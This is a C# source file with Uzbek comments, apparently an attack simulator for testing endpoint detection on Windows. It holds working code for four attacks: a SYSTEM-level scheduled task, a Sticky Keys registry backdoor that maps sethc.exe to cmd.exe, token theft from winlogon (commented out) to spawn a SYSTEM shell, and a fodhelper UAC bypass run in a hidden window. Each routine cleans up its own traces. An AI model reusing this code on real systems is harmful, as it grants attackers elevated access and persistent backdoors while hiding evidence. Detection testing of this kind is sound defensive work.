using Microsoft.Win32;
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;

namespace AdvancedUACBypass
{

    class Program
    {
        static void Main(string[] args)
        {
            Console.WriteLine("--- EDR Task Scheduler Hujum Simulyatori ---");

            // 1. Sozlamalar
            string taskName = "EDR_System_Notepad_Hujumi";
            string payloadPath = @"C:\Windows\System32\notepad.exe"; // Yoki cmd.exe / powershell.exe

            // 2. Buyruqlar (Argumentlar)
            // /sc once -> Bir marta ishlasin
            // /st 00:00 -> Vaqt muhim emas, chunki biz uni qo'lda (force) yurgizamiz
            // /ru SYSTEM -> Eng yuqori huquq!
            string createArgs = $"/create /tn \"{taskName}\" /tr \"{payloadPath}\" /sc once /st 00:00 /ru SYSTEM /f";
            string runArgs = $"/run /tn \"{taskName}\"";
            string deleteArgs = $"/delete /tn \"{taskName}\" /f";

            try
            {
                // QADAM 1: Vazifani tizimga qo'shish
                Console.WriteLine("\n[*] 1. Rejalashtirilgan vazifa yaratilmoqda...");
                RunCommand("schtasks.exe", createArgs);
                Console.WriteLine("[+] Vazifa muvaffaqiyatli yaratildi.");

                // QADAM 2: Vazifani darhol ishga tushirish (SYSTEM huquqi bilan)
                Console.WriteLine("\n[*] 2. Vazifa SYSTEM huquqi bilan ishga tushirilmoqda...");
                RunCommand("schtasks.exe", runArgs);
                Console.WriteLine("[+] Vazifa ishga tushirildi! (Task Manager'ga qarang)");

                // QADAM 3: EDR monitoring uchun pauza
                Console.WriteLine("\n[!] DIQQAT: EDR agentingiz hozir 'schtasks.exe' buyruqlarini ushlagan bo'lishi kerak.");
                Console.WriteLine("    Natijani ko'rish va tizimni tozalash uchun 'Enter' tugmasini bosing.");
                Console.ReadLine();

                // QADAM 4: Tozalash
                Console.WriteLine("[*] 3. Tizim tozalanmoqda...");
                RunCommand("schtasks.exe", deleteArgs);
                Console.WriteLine("[+] Hamma izlar o'chirildi.");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"\n[-] XATOLIK: {ex.Message}");
            }

            Console.ReadKey();
        }

        static void RunCommand(string exe, string args)
        {
            ProcessStartInfo psi = new ProcessStartInfo(exe, args)
            {
                CreateNoWindow = true,
                UseShellExecute = false,
                RedirectStandardError = true
            };
            using (Process p = Process.Start(psi))
            {
                p.WaitForExit();
                if (p.ExitCode != 0)
                {
                    string err = p.StandardError.ReadToEnd();
                    throw new Exception(err);
                }
            }
        }

        static void Main2(string[] args)
        {
            Console.WriteLine("--- Sticky Keys (IFEO) Hujum Simulyatori ---");

            // Reestr yo'li
            string registryPath = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options";
            string subKeyName = "sethc.exe";
            string debuggerValue = @"C:\windows\system32\cmd.exe";

            try
            {
                // 1-qadam: Hujumni amalga oshirish (Reestrga orqa eshik yaratish)
                Console.WriteLine("\n[*] 1-BOSQICH: Reestrga o'zgartirish kiritilmoqda...");

                using (RegistryKey key = Registry.LocalMachine.OpenSubKey(registryPath, true))
                {
                    if (key != null)
                    {
                        using (RegistryKey subKey = key.CreateSubKey(subKeyName))
                        {
                            subKey.SetValue("Debugger", debuggerValue, RegistryValueKind.String);
                        }
                        Console.WriteLine("[+] Muvaffaqiyatli! sethc.exe -> cmd.exe ga yo'naltirildi.");
                    }
                }

                // 2-qadam: EDR agentingiz loglarni yig'ib olishi uchun pauza
                Console.WriteLine("\n[*] 2-BOSQICH: EDR agentingiz hodisani aniqlashi uchun kutilmoqda...");
                Console.WriteLine("    [!] Hozir reestrni tekshirishingiz yoki Win+L qilib Lock ekranda Shift ni 5 marta bosib ko'rishingiz mumkin.");
                Console.WriteLine("    Davom etish va tizimni tozalash uchun 'Enter' tugmasini bosing.");
                Console.ReadLine();

                // 3-qadam: Tozalash (Izlarni yo'qotish)
                Console.WriteLine("[*] 3-BOSQICH: Tizim tozalanmoqda...");
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey(registryPath, true))
                {
                    if (key != null)
                    {
                        key.DeleteSubKeyTree(subKeyName, false);
                        Console.WriteLine("[+] Tozalash yakunlandi. Yaratilgan orqa eshik reestrdan o'chirildi.");
                    }
                }
            }
            catch (UnauthorizedAccessException)
            {
                Console.WriteLine("\n[-] XATOLIK: Dastur reestrga yozish huquqiga ega emas!");
                Console.WriteLine("    Iltimos, Visual Studio'ni yoki .exe faylni 'Administrator' huquqida ishga tushiring.");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"\n[-] Kutilmagan xatolik: {ex.Message}");
            }

            Console.WriteLine("\nSimulyatsiya tugadi. Chiqish uchun istalgan tugmani bosing.");
            Console.ReadKey();
        }
        /*
        // 1. Tokenni ochish
        [DllImport("advapi32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);

        // 2. Tokendan nusxa olish
        [DllImport("advapi32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        public extern static bool DuplicateTokenEx(IntPtr hExistingToken, uint dwDesiredAccess,
            IntPtr lpTokenAttributes, uint ImpersonationLevel, uint TokenType, out IntPtr phNewToken);

        // 3. Nusxalangan token bilan yangi jarayon yaratish
        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        public static extern bool CreateProcessWithTokenW(IntPtr hToken, uint dwLogonFlags,
            string lpApplicationName, string lpCommandLine, uint dwCreationFlags, IntPtr lpEnvironment,
            string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        // Kerakli strukturalar
        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        public struct STARTUPINFO
        {
            public int cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public int dwX;
            public int dwY;
            public int dwXSize;
            public int dwYSize;
            public int dwXCountChars;
            public int dwYCountChars;
            public int dwFillAttribute;
            public int dwFlags;
            public short wShowWindow;
            public short cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        public static void Main()
        {
            // Diqqat: Haqiqiy kodda bu yerdan oldin "SeDebugPrivilege" huquqini yoqish kerak bo'ladi, 
            // aks holda winlogon.exe ga ruxsat bermaydi.

            Console.WriteLine("[*] SYSTEM jarayoni qidirilmoqda (winlogon)...");
            Process[] processes = Process.GetProcessesByName("winlogon");
            if (processes.Length == 0)
            {
                Console.WriteLine("[-] Winlogon topilmadi!");
                return;
            }

            Process targetProcess = processes[0];
            IntPtr targetHandle = targetProcess.Handle;
            IntPtr targetToken = IntPtr.Zero;

            // 1. Winlogon (SYSTEM) tokenini ochamiz (TOKEN_DUPLICATE = 0x0002)
            Console.WriteLine($"[*] {targetProcess.ProcessName} (PID: {targetProcess.Id}) tokeni ochilmoqda...");
            if (!OpenProcessToken(targetHandle, 0x0002, out targetToken))
            {
                Console.WriteLine("[-] Tokenni ochishda xatolik!"); return;
            }

            // 2. Tokendan o'zimiz uchun to'laqonli (Primary) nusxa olamiz
            IntPtr duplicatedToken = IntPtr.Zero;
            // SecurityImpersonation = 2, TokenPrimary = 1, TOKEN_ALL_ACCESS = 0xF01FF
            Console.WriteLine("[*] Tokendan nusxa olinmoqda (DuplicateTokenEx)...");
            if (!DuplicateTokenEx(targetToken, 0xF01FF, IntPtr.Zero, 2, 1, out duplicatedToken))
            {
                Console.WriteLine("[-] Nusxa olishda xatolik!"); return;
            }

            // 3. Nusxa olingan SYSTEM tokeni bilan cmd.exe ni ochamiz
            STARTUPINFO si = new STARTUPINFO();
            si.cb = Marshal.SizeOf(typeof(STARTUPINFO)); // Xotira hajmini aniq belgilash
            si.lpDesktop = @"Winsta0\Default"; // CMD oynasi joriy ekranda ko'rinishi uchun muhim!

            PROCESS_INFORMATION pi = new PROCESS_INFORMATION();

            Console.WriteLine("[*] SYSTEM huquqida cmd.exe ishga tushirilmoqda...");

            bool result = CreateProcessWithTokenW(
                duplicatedToken,
                1, // LOGON_WITH_PROFILE
                "C:\\Windows\\System32\\cmd.exe",
                null,
                0,
                IntPtr.Zero,
                null,
                ref si,
                out pi);

            if (result)
            {
                Console.WriteLine($"[+] Muvaffaqiyatli! Yangi CMD oynasi ochildi. PID: {pi.dwProcessId}");
            }
            else
            {
                Console.WriteLine($"[-] Xatolik yuz berdi. Error Code: {Marshal.GetLastWin32Error()}");
            }
        }
        */
        static void Main1(string[] args)
        {
            Console.WriteLine("[*] UAC Bypass (Fodhelper) simulyatsiyasi boshlanmoqda...");

            // 1. Manzillarni aniqlash
            // Windows 64-bit tizimlarda System32 manzilini aniq ko'rsatamiz
            string system32Path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "System32");
            string fodhelperPath = Path.Combine(system32Path, "fodhelper.exe");

            string registryPath = @"Software\Classes\ms-settings\Shell\Open\command";
            string payload = "cmd.exe"; // Bu yerda istalgan zararli kodni sinab ko'rish mumkin

            // Fayl borligini tekshirish
            if (!File.Exists(fodhelperPath))
            {
                Console.WriteLine($"[-] Xatolik: {fodhelperPath} topilmadi!");
                return;
            }

            try
            {
                // 2. Reyestr kalitlarini yaratish
                // EDR bu bosqichda HKCU dagi shubhali o'zgarishni sezishi kerak
                Console.WriteLine($"[*] Reyestrga yozilmoqda: HKCU\\{registryPath}");

                using (RegistryKey key = Registry.CurrentUser.CreateSubKey(registryPath))
                {
                    if (key != null)
                    {
                        // Default qiymatga payloadni yozamiz
                        key.SetValue("", payload);
                        // Fodhelper uchun zarur bo'lgan bo'sh qiymat
                        key.SetValue("DelegateExecute", "");
                        Console.WriteLine("[+] Reyestr kalitlari muvaffaqiyatli o'rnatildi.");
                    }
                }

                // 3. Fodhelper.exe ni ishga tushirish
                // Bu jarayon auto-elevated (avtomatik admin huquqi bilan) ishga tushadi
                Console.WriteLine("[*] fodhelper.exe ishga tushirilmoqda...");

                ProcessStartInfo startInfo = new ProcessStartInfo
                {
                    FileName = fodhelperPath,
                    UseShellExecute = true,
                    WindowStyle = ProcessWindowStyle.Hidden // Foydalanuvchiga sezilmasligi uchun
                };

                Process.Start(startInfo);

                Console.WriteLine("[+] fodhelper.exe chaqirildi. Admin huquqidagi CMD ochilganini tekshiring.");

                // 4. EDR loglari va tahlil uchun kutish
                Console.WriteLine("[*] EDR tahlili uchun 5 soniya kutilmoqda...");
                Thread.Sleep(5000);

                // 5. Tozalash (Cleanup)
                // Forensic izlarni kamaytirish uchun reyestrni o'chiramiz
                Console.WriteLine("[*] Izlarni tozalash (Cleanup)...");
                Registry.CurrentUser.DeleteSubKeyTree(@"Software\Classes\ms-settings", false);
                Console.WriteLine("[+] Reyestr asl holiga qaytarildi.");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Kutilmagan xatolik: {ex.Message}");
            }

            Console.WriteLine("\n[*] Jarayon yakunlandi. Enter tugmasini bosing.");
            Console.ReadLine();
        }
    }
}